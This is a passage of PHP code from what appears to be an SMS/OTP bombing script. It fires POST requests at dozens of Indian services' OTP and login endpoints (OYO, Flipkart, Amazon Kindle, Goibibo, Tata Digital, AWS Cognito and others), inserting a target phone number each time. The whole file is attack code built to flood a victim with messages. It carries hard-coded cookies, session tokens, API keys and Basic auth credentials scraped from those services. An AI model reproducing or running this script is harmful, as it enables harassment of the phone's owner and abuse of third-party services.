$headers33 = array("content-length: 65","accept: application/json, text/plain, */*","__requestverificationtoken: gCEF79GSaBERr4-vpC14uiCIkDTV6Jm5PO06Cm63BZGRwfyMTqbkzeL5eaWXzodIQPPXlyDid2ynfJdydCzjIK0hYF4MbCri_rRbk86pEXI1:EDJLBLVEC3ZOzqVVuNIUhabL8BuntR1v28TOP3i1SV2YlGbLhdU45A_vRyMnmeEx5CwUGFgMxiks8XSk6jyqFt-8vbT9q38S1M-cp-e3mGI1","user-agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36","content-type: application/json;charset=UTF-8","origin: https://online.kfc.co.in","sec-fetch-site: same-origin","sec-fetch-mode: cors","sec-fetch-dest: empty","referer: https://online.kfc.co.in/login","accept-encoding: gzip, deflate, br","accept-language: en-GB,en-US;q=0.9,en;q=0.8","cookie: KFCI.A.SID=hfnpjdamye03xm3bwln0fayh","cookie: KFCI.OM=None","cookie: KFCI.ASD=False","cookie: KFCI.IPO=False","cookie: KFCI.CHNL=All","cookie: KFCI.ReMe=False","cookie: KFCI.LC=en-US","cookie: KFCI.IMS=False","cookie: KFCI.A.SID_o=hfnpjdamye03xm3bwln0fayh","cookie: bm_mi=1BFF4A69099EF3BC69EA40F0C80FB8C9~K5G6Tj8w901ZqQ0JIe8qWaCSjf9bz/99J2Tx5FlMgKX98W5RRsVhRiJmhOGxou/Y2artSjkeXH2cM3Kq6chzkeTTieVWJylRhINDNmRnkqE+lxCsoBma4jYDLU17TGI8SaeAxNCPw/S4M8jnzogdpZ9QzD3h2zN2H0WG2GnPCahNOcxru+15CleR6O3s0OsQ6HfFcSu/lL5p5oH8GeQ7JgZlh3P1C+UvLzmDnK3/f07WSAHWGRckOnIpGysJ8QKm/shLDahMAUxJ3oL7jIFPrQ6XsV5ylp/HuRPebXsMVfg=","cookie: _gcl_au=1.1.845546206.1604630674","cookie: ak_bmsc=4FE27B50A9B80D15CF1D55C39523443B172C0A265341000090B8A45F55833F30~pli8UrdkrI07pAQBH2JGt3rIBfxlZQBDT8WAOA7x8O/cPKvy21y/cxD0QXUR6Q2kYdwRNiRJ5B6asZBoXki6o2A0gdsVSj5OpRnVPzMQ0yzq+Ei+IVvO4POXas6r0fYuNmw5rMoIZrCRSeVOOG5fEKzTuWEXdOmwrsqIYQMYz/3evxeNsngZrlfcdfOyw9IpEXy0maOcFa82x6pWPhefa3zIl+zZ1RL391bIJ2sH70YN5i/MYX2EDLM7dp/Fq97GkjqaIvpCuTn3LmvystF5NZ0g==","cookie: _fbp=fb.2.1604630674370.1710006263","cookie: _ga=GA1.3.924376737.1604630674","cookie: _gid=GA1.3.1925208778.1604630674","cookie: _gat_UA-39424837-1=1","cookie: _uetsid=00e3c2a01fda11ebb1d63d0c794fc931","cookie: _uetvid=00e468d01fda11ebaabc69b79368741a","cookie: bm_sv=EE89EF5242A5A9C5DAE358F5D91CAE0E~W0PiQJHa0PUVd22zofMsOSurjX2iE6F2XiLtxcFi+cA5EHNGsW0hSc0pvi/kH5RD/K142phBaS3Z8B83mEDNXl2mgJYQFPhG56klxri+J1JOlKTp2jNP8SMAiiaHy91U5CIwuwqSI5THfHT8qwz2CtP4BRSku8C48kIvoYIKkEY=","cookie: AWSALB=KahKZqZcp+A7FITjOUPAtu3y+jr1LAuvXdGPkSOi2Zx6DEA5yUj4yvIMlUjgYLOnBZLOO4IGg2SEMlkoHnxWMl2SDoszVl5JdtTKkQl9VDnao3gcDh7XCxY5dyag","cookie: AWSALBCORS=KahKZqZcp+A7FITjOUPAtu3y+jr1LAuvXdGPkSOi2Zx6DEA5yUj4yvIMlUjgYLOnBZLOO4IGg2SEMlkoHnxWMl2SDoszVl5JdtTKkQl9VDnao3gcDh7XCxY5dyag");
$responce=ksa($url33,$data33,$headers33,'POST','0');


$url34="https://bff.oyorooms.com/identity/api/v1/otp/generate_by_phone?sms_auto_retrieval=true&version=20364&partner_app_version=20364&android_id=c194fb4c389b173c&idfa=33bf4828-ac4b-46c2-aa8b-f81ac7045fa2&sid=1604825007781";
$data34='{"phone":"'.$number.'","country_code":"+91","country_iso_code":"IN","nod":"4","send_otp":true,"devise_role":"Consumer_Guest"}';
$headers34=array('access_token: QmpDZlRxZWo2UkZ5M3pSeHZ5NW46bi13NHN0ZTV5V1I1aGpCUVVHOUM= 
','Authorization: Basic QmpDZlRxZWo2UkZ5M3pSeHZ5NW46bi13NHN0ZTV5V1I1aGpCUVVHOUM= 
','OYO_AB_CONFIG: 1604825056398|aaaa:0 
','Accept-Encoding: gzip 
','client_type: Android App 
','Accept-Language: en 
','SEGMENT_CONFIG: default 
','Content-Type: application/json 
','User-Agent: Dalvik/2.1.0 (Linux; U; Android 8.1.0; vivo 1820 Build/O11019) 
','Host: bff.oyorooms.com 
','Connection: Keep-Alive 
'); 
$responce=ksa($url34,$data34,$headers34,'POST','0');
   

 $url35 = "https://win.justdial.com/01march2019/sendvcode.php?mobile='.$number.'&fname=Shafeeq&wap=1&source=1&native=1&version=624&resend=0&country=IN&ln=en&sid=";
$data35 = "";
$headers35 = array('Host: win.justdial.com','User-Agent: Dalvik/2.1.0 (Linux; U; Android 10; RMX1851 Build/QKQ1.190918.001',
'Connection: Keep-Alive');
$responce=ksa($url35,$data35,$headers35,'POST','1');


  $url36 = "https://www.amazon.in/kindle-dbs/ajax/SendSMSorEmail?ref=kcpapp_snt";
$data36 = "recipient='.$number.'&client=kcp&communicationType=sms";
$headers36 = array("x-requested-with: XMLHttpRequest","user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:59.0) Gecko/20100101 Firefox/59.0","content-type: application/x-www-form-urlencoded; charset=utf-8","content-length: 53","accept-encoding: gzip");

$responce=ksa($url36,$data36,$headers36,'POST','1');
   


$url37="https://api.nnnow.com/d/apiV2/otp/generateOtp/v1/flash";
$data37='{"mobileNumber":"'.$number.'","otpTemplateId":"5b4e2e49b70e040008ffbcbe"}';
$headers37=array('Host: api.nnnow.com
','Connection: keep-alive
','correlationId: 187da741-da77-4573-9f89-9d2f98b41b9e
','accept: application/json
','module: odin
','clientSessionId: 1613224901722
','User-Agent: Mozilla/5.0 (Linux; Android 10; RMX1851) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.185 Mobile Safari/537.36
','bbversion: v2
','Content-Type: application/json
','Origin: https://www.nnnow.com
','Sec-Fetch-Site: same-site
','Sec-Fetch-Mode: cors
','Sec-Fetch-Dest: empty
','Referer: https://www.nnnow.com/
','Accept-Encoding: gzip, deflate, br
','Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
');

$responce=ksa($url37,$data37,$headers37,'POST','1');
   

$url38 = "https://www.flipkart.com/api/5/user/otp/generate";
$data38 = "loginId=%2B91'.$number.'&state=VERIFIED&churnEmailRequest=false";
$headers38 = array("Cookie: T=BR%3Acjvqzhglu1mzt95aydzhvwzq1.1558031092050; SWAB=build-44be9e47461a74d737914207bcbafc30; lux_uid=155867904381892986; AMCVS_17EB401053DAF4840A490D4C%40AdobeOrg=1; AMCV_17EB401053DAF4840A490D4C%40AdobeOrg=-227196251%7CMCIDTS%7C18041%7CMCMID%7C63273353035509304576927719203948933246%7CMCAID%7CNONE%7CMCOPTOUT-1558686245s%7CNONE%7CMCAAMLH-1559283845%7C12%7CMCAAMB-1559283845%7Cj8Odv6LonN4r3an7LhD3WZrU1bUpAkFkkiY1ncBR96t2PTI; s_cc=true; SN=2.VI8085A6A237EB4C62836C8809F0D312EB.SI21A9EC4E99B949B2ACE6361B3F0208CC.VS187649B2B06A44C69824006710CB6D83.1558679078; gpv_pn=HomePage; gpv_pn_t=Homepage; S=d1t17GQVqPz9KPzobP3M4GQkjPy34TjfJxI4SbXVIvhwzm3mE13vfSEulmf90D/7L710qUpMq8mA0k2bx6b2DuwIS4g==; s_sq=%5B%5BB%5D%5D","Accept: */*","Connection: keep-alive","User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.157 Safari/537.36","Referer: https://www.flipkart.com/","Host: www.flipkart.com","Accept-Encoding: gzip, deflate, br","Save-Data: on","X-user-agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.157 Safari/537.36 FKUA/website/41/website/Desktop","Accept-Language: en-IN,en;q=0.9,en-GB;q=0.8,en-US;q=0.7,hi;q=0.6","Content-Type: application/x-www-form-urlencoded","Content-Length: 62");
$responce=ksa($url38,$data38,$headers38,'POST','1');


$url39="https://api.irl.com/2.0/user/auth";
    
$data39='phone='.$number.'&app_download_token=e7aa8c9d-ae83-425f-b010-ae6f552e6977&iso_code=IN';
$headers39=array('host: api.irl.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data39).'',
'accept-encoding: gzip',
'',
'accept:application/json',

'auth:MwvviWahFNXdSBMuPglv6fZAtuVfge',
'version:4.11.0',
'client-timezone:Asia/Kolkata',
);
  $responce=ksa($url39,$data39,$headers39,'POST','1');


$url40="https://node2.licious.in/api/v2/otp-signup";
    
$data40='{"otp_on_call":false,"number":"'.$number.'"}';
$headers40=array('host: node2.licious.in',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data40).'',
'accept-encoding: gzip',
'',
'accept:application/json',

'token:tk_kzfihpym',
'{"customer_key":"g_kzfihqkn","phone":"'.$number.'","captcha_token":""}',
'');
$responce=ksa($url40,$data40,$headers40,'POST','1');



$url41="https://www.goibibo.com/api/auth/v1.0/request_login_otp/";
    
$data41='
flavour=android&otp_resend=false&mobile='.$number.'&send_otp=true&hash=15e7096a3e254f69190591af4f0cb8a0&';

$headers41=array('host: www.goibibo.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data41).'',
'accept-encoding: gzip',
'DEVICE-ID: '.substr(md5($number),0,16).'',
'accept:application/json',

'X-acf-sensor-data:1,a,kgUoCvpw6BKqjnR6fJLP9KaInKq3f+S0lB9aGBvZh6SHQecVWe7YAWxP6QHPV2of9gopjHfr2q4hMOJnf7fh0y8zRhUZcfj3PZBjIpjGMHZYzCzv+M5lyfqyChMc9NG7OkSO55/bkvkKtECv3aur1LMJ7cunYhlAzZUF+x2SwfA=,IOStWvkHS/W3a8mgYc9x/tHOS1lTJxYaR+zUqqSi1FJyu8Q7BqAC5ji0t14W2x6vbN6RXxofp4OUIn5OXSwi/oChKtpIZ2uR/eAHCUdp4/O1AKuYGg7bKtihPIsT1KqntDunYpD4aiksyrsbF8Vv/Qf8E90jNqMoqdxOr6VAq3Q=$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$0,0,1000',
'DEVICE-GOIBIBO:2d06c7f4288f2709a1d0dc8506e57f2b',
'DEVICE-GOOGLE:87b599b2-5b6c-4630-b20d-1f9e7e9299ab',
'X-GO-FLAVOR:android',
'Connection:Keep-Alive',
'flavour:android',
'MOBILE-SESSION-ID:1',
'APPVERSION-GOIBIBO:1969'
);
$responce=ksa($url41,$data41,$headers41,'POST','1');


$url42="https://cognito-idp.ap-south-1.amazonaws.com/";
    
$data42='{"AuthFlow":"CUSTOM_AUTH","ClientId":"6p2b093b6r0bsn0df48g8kc2ks","AuthParameters":{"USERNAME":"+91'.$number.'"},"ClientMetadata":{}}';
$headers42=array('host: cognito-idp.ap-south-1.amazonaws.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data42).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',

'x-amz-target:AWSCognitoIdentityProviderService.InitiateAuth ',
'x-amz-user-agent:aws-amplify/0.1.x react-native',
'Connection:Keep-Alive',
'Content-Type:application/x-amz-json-1.1'
);
$responce=ksa($url42,$data42,$headers42,'POST','0');

$url43="https://api.tatadigital.com/api/v2/sso/check-phone";
    
$data43='{"countryCode":"91","phone":"'.$number.'","sendOtp":true}';
$headers43=array('host: api.tatadigital.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data43).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',

'client_id:TATACLIQ-ANDROID-APP',
'content-type:application/json; charset=UTF-8',
'appplatform:android',
'appversion:41'

);
$responce=ksa($url43,$data43,$headers43,'POST','1');


$url44="https://nodeserver.crownit.in/api/users";
    
$data43='registrationStatusId=8928969&screenParam=None&onboarding_survey_token_id=&onboardingSurveyId=1876&onboardingSubmit=0&onboarding_image_reward_id=&onboardingImageSurveyId=1918&onboarding_image_token_id=&screenName=Registration+Screen&deviceId=8d05e2f6ec5187f5&phoneNo='.$number.'&onboarding_survey_reward_id=&';
$headers44=array('host: nodeserver.crownit.in',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data44).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',

'Authorization:Basic bnVsbDpudWxs ',
'Content-Type:application/x-www-form-urlencoded; charset=UTF-8',
'session:926a54d51d56157639bed6965aff2ded283013b12bca37a381399501539dda52',
'Connection:Keep-Alive','Api-Version:70'
);
$responce=ksa($url44,$data44,$headers44,'POST','0');


$url45="https://apilive.godutchpay.in/v1/login/resendotp?mobileNo=+91'.$number.'";
    
$data45='';
$headers45=array('host: apilive.godutchpay.in',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data45).'',
'accept-encoding: gzip',
'accept:application/json',

'x-api-key:xpw6gpCRCg3R3ijEaMiIl7IR2ldqPDqOd50XvAti',
'accept:application/json, text/plain, */*',
'x-gdp-app-version:3.0.340',
'x-gdp-package-name:com.godutchapp',
'x-gdp-app-device:android',
'x-gdp-device-id:'.substr(md5($number),0,16).''
);
$responce=ksa($url45,$data45,$headers45,'POST','0');


$url46="https://www.rupeehall.com/app/lrhdan/tfsoeiq";
    
$data46='tsekbcczjaopbq='.$number.'&bmwsfykk=91';
$headers46=array('host: www.rupeehall.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data46).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',

'Connection:keep-alive',
'zntebjj:uiGcamEaW0',
'mjzem:1644365181582',
'Accept-Encoding:identity',
'rcqcnwl:8ad51e717ac0d7ff860336419ce3d242',
'iturzfx:en',
'zkpdk:default',
'yketqjxjrtg:0',
'syoqh:com.rupeehall.app',
'ujvuq:1.0.1',
'Content-Type:application/x-www-form-urlencoded;charset=UTF-8',
''
);
$responce=ksa($url46,$data46,$headers46,'POST','0');

$url47="https://www.wmall.co.in/api/auth/otp/create";
    
$data47='{"contact_number":"'.$number.'","platform":"android"}';
$headers47=array('host: www.wmall.co.in',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data47).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',
'wm_android_version:13.9',
'wm_platform:android',
'content-type:application/json; charset=UTF-8'
);
$responce=ksa($url47,$data47,$headers47,'POST','0');


$url48="https://www.market-pulse.in/api/v2/new_users.json";
    
$data48='{"new_user":{"device_id":"'.substr(md5($number),0,16).'","mobile_number":"'.$number.'"}}';
$headers48=array('host: www.market-pulse.in',
'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data48).'',
'accept-encoding: gzip',
'content-type:application/json; charset=UTF-8'
);
$responce=ksa($url48,$data48,$headers48,'POST','0');

$url49="https://mybillbook.in/api/request_otp";
    
$data49='{"mobile_number":"'.$number.'"}';
$headers49=array('host: mybillbook.in',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data49).'',
'accept-encoding: gzip',
'device-id:'.substr(md5($number),0,16).'',
'accept:application/json',

'authorization:Bearer',
'client:android',
'content-type:application/json; charset=UTF-8',
'client-version:180'
);
$responce=ksa($url49,$data49,$headers49,'POST','0');


$url50="https://service.aasaan.shop/api/v1/stores/accounts/signupResendMobileOTP";
    
$data50='{"data":{"mobileNumber":"'.$number.'"}}';
$headers50=array('host: service.aasaan.shop',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data50).'',
'accept-encoding: gzip',
'device-id:'.substr(md5($number),0,16).'',
'accept:application/json, text/plain, */*',

'content-type:application/json;charset=UTF-8',
'x-requested-with:shop.aasaan.app',
'origin:http://localhost',
'referer:http://localhost/','sec-fetch-dest:empty','sec-fetch-mode:cors',
);
$responce=ksa($url50,$data50,$headers50,'POST','0');

$url51="https://us-central1-bikai-d5ee5.cloudfunctions.net/generateOTP";
    
$data51='{"phone":"+91'.$number.'"}';
$headers51=array('host: us-central1-bikai-d5ee5.cloudfunctions.net',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data51).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'content-type:application/json; charset=utf-8'
);
$responce51=ksa($url51,$data51,$headers51,'POST','0');

    $url52="https://cms-api.harappa.education/v1/auth/app/login-mobile";
    
$data52='{"mobile":"'.$number.'"}';
$headers52=array('host: cms-api.harappa.education',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data52).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'accept:application/json',
'authorization:Bearer',
'platform:ANDROID',
'content-type:application/json'
);
$responce52=ksa($url52,$data52,$headers52,'POST','0');

$url53="https://mmapi.mccoymart.com/accounts/authenticate";
    
$data53='{"device_id":"'.substr(md5($number),0,16).'","device_name":"android","fcm_token":"dipE2fKgSTO_5SECGtyv5G:APA91bEQgfp1ysKi23g3WlQFNL4OWBPdkjfx_WApGcxA453BQ4k8LKB9WgswnSf-xtzVqqGm9Mb8hFCteyEFipplYAF1CPCtRU4V-TPJvSIKF7wT1UjtUL72pd1u6CYJcy7Dkf__7TXc","mobile":"'.$number.'"}';
$headers53=array('host: mmapi.mccoymart.com',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data53).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'Content-Type:application/json; charset=UTF-8'
);
$responce53=ksa($url53,$data53,$headers53,'POST','0');

$url54="https://pickright.in/users/signin";
    
$data54='{"countryCode":91,"mobileNumber":"'.$number.'","isAccountCreate":false}';
$headers54=array('host: pickright.in',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data54).'',
'accept-encoding: gzip',
'Sec-Fetch-Dest:empty',

'Connection:keep-alive',
'Accept:application/json, text/plain, */*',
'Cache-Control:no-cache',
'Authorization:Basic cGlja3JpZ2h0LWlkOnBpY2tyaWdodC1zZWNyZXQ=',
'Content-Type:application/json',
'Sec-Fetch-Mode:cors',
'Sec-Fetch-Site:cross-site',
'X-Requested-With:in.pickright.app'

);
$responce54=ksa($url54,$data54,$headers54,'POST','0');


$url56="https://api.phablecare.com/api/v2/authenticate/generate-otp";
    
$data56='{"countryCode":"+91","device":{"appType":0,"deviceId":"'.substr(md5($number),0,16).'","languageCode":"eng","make":"Realme","messagingToken":"e8ha-x1WS7C1ZZXENxnvV0:APA91bHRwaMKrq6yWjw4T0Jablsl8lGAzSaKY5_NhxWYJ7ac5yEsymQ0hrOeVF6rDWKPFWj8BR1cVVwfZuZaF3f-aCAr6O1KCBt-o8zr3Y_JPpEMtUdDa9KRR2Hwl4KX2NmWK84mFW6E","model":"Realme 3 Pro","osVersion":"12","platform":0},"ph":"'.$number.'"}';
$headers56=array('host: api.phablecare.com',
'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data56).'',
'accept-encoding: gzip',
'content-type:application/json; charset=UTF-8',
'platform:0','appversion:6.7','apptype:0');

  $url57="https://api.bidzapp.in/api/users";
    
$data57='{"phone_number":"'.$number.'"}';
$headers57=array('host: api.bidzapp.in',

'user-agent:'.$User_Agent.'',
'language: en',
'accept-language: en-IN',
'content-length: '.strlen($data57).'',
'accept-encoding: gzip',
'deviceid: '.substr(md5($number),0,16).'',
'',
'content-type:application/json;charset=utf-8',
'accept:application/json, text/plain, */*'

);
$responce57=ksa($url57,$data57,$headers57,'POST','0');



$url58="https://pencilton.com/api/v1/user";
    
$data58='{"phone":"+91'.$number.'"}';
$headers58=array('host: pencilton.com',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data57).'',
'accept-encoding: gzip',
'Connection:Keep-Alive',
'Content-Type:application/json'
);
$responce58=ksa($url58,$data58,$headers58,'POST','1');

$url59="https://api.reward.me/graphql/";
    
$data59='{"operationName":"RequestOtpCode","variables":{"phoneNumber":"+91'.$number.'","deviceID":"'.substr(md5($number),0,16).'","action":"ENTER","locale":"EN_US"},"query":"mutation RequestOtpCode($phoneNumber: String!, $deviceID: String!, $locale: Locale!, $action: SMSOtpAction!) {\n  requestOtpCode(phoneNumber: $phoneNumber, deviceID: $deviceID, locale: $locale, action: $action)\n}\n"}';
$headers59=array('host: api.reward.me',

'user-agent:'.$User_Agent.'',
'content-length: '.strlen($data59).'',
